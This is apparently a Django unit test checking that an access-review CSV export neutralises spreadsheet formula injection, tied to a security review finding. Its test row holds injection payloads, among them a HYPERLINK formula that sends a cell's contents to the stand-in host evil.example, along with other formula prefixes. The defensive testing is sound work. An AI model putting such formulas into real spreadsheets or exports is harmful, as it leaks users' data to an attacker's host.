"""The access-review CSV can't carry a spreadsheet formula
(docs/SECURITY_REVIEW.md, CSV injection finding)."""

import csv
import io

from django.test import SimpleTestCase

from .access_review import rows_to_csv


class AccessReviewCsvInjectionTests(SimpleTestCase):
    def test_formula_prefixes_are_neutralized(self):
        row = {
            "user": '=HYPERLINK("https://evil.example/?"&A2,"x")',
            "email": "+cmd@example.com",
            "scope": "project",
            "target": "@SUM(1+1)",
            "roles": "-2+3",
            "module": "\tcatalog",
            "actions": "view",
            "source": "role",
        }
        parsed = next(csv.DictReader(io.StringIO(rows_to_csv([row]))))
        for key in ("user", "email", "target", "roles", "module"):
            with self.subTest(key):
                self.assertTrue(parsed[key].startswith("'"), parsed[key])
        self.assertEqual(parsed["actions"], "view")
        self.assertEqual(parsed["scope"], "project")
